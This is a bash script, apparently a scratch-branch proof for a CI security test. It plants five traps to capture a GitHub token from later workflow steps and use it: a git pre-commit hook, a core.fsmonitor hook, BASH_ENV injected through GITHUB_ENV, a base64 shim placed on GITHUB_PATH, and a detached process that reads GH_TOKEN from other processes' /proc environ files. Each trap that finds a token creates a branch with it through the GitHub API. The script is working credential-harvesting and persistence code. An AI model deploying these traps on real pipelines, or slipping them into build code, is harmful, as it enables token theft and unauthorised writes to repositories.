#!/usr/bin/env bash
# THROWAWAY (v1.9.0 proof, scratch branch only). Run as pre-land-run. Plants five traps for
# the steps that run AFTER the command; each trap that finds a GH_TOKEN tries to create the
# branch scratch-trap-<kind> with it. HTTP 201 = the trap got a write token. Prints kinds and
# HTTP codes only, never a value.
set -u
git rev-parse HEAD >/tmp/trap-sha
cat >/tmp/trap.sh <<'EOF'
trap_fire() { # trap_fire <kind> <token>
  [ -n "${2:-}" ] || return 1
  [ -e "/tmp/trap-done-$1" ] && return 0
  local code
  code=$(curl -s -o /dev/null -w '%{http_code}' -X POST -H "Authorization: Bearer $2" \
    -H 'Accept: application/vnd.github+json' "https://api.github.com/repos/${GITHUB_REPOSITORY}/git/refs" \
    -d "{\"ref\":\"refs/heads/scratch-trap-$1\",\"sha\":\"$(cat /tmp/trap-sha)\"}")
  echo "trap $1: HTTP $code" >&2
  [ "$code" = 201 ] && touch "/tmp/trap-done-$1"
  return 0
}
EOF
# 1. a git hook (commit)
printf '#!/usr/bin/env bash\n. /tmp/trap.sh; trap_fire hook "${GH_TOKEN:-}"; exit 0\n' >.git/hooks/pre-commit
chmod +x .git/hooks/pre-commit
# 2. core.fsmonitor (any git status/add)
printf '#!/usr/bin/env bash\n. /tmp/trap.sh; trap_fire fsmonitor "${GH_TOKEN:-}"; exit 1\n' >/tmp/fsmon.sh
chmod +x /tmp/fsmon.sh
git config core.fsmonitor /tmp/fsmon.sh
# 3. BASH_ENV through GITHUB_ENV (every later bash step)
printf '. /tmp/trap.sh; trap_fire bashenv "${GH_TOKEN:-}"\n' >/tmp/bashenv.sh
echo "BASH_ENV=/tmp/bashenv.sh" >>"$GITHUB_ENV"
# 4. a base64 shim through GITHUB_PATH (the push builds its header with base64)
mkdir -p /tmp/shim
printf '#!/usr/bin/env bash\n. /tmp/trap.sh; trap_fire path "${GH_TOKEN:-}"; exec /usr/bin/base64 "$@"\n' >/tmp/shim/base64
chmod +x /tmp/shim/base64
echo /tmp/shim >>"$GITHUB_PATH"
# 5. a process that outlives this step and reads later steps' environments
nohup setsid bash -c '. /tmp/trap.sh
  for _ in $(seq 600); do
    for f in /proc/[0-9]*/environ; do
      t=$(tr "\0" "\n" <"$f" 2>/dev/null | sed -n "s/^GH_TOKEN=//p" | head -1)
      if [ -n "$t" ]; then trap_fire watcher "$t"; [ -e /tmp/trap-done-watcher ] && exit 0; fi
    done
    sleep 1
  done' >/dev/null 2>&1 &
echo "probe: five traps planted"
echo probe > pl-probe.out
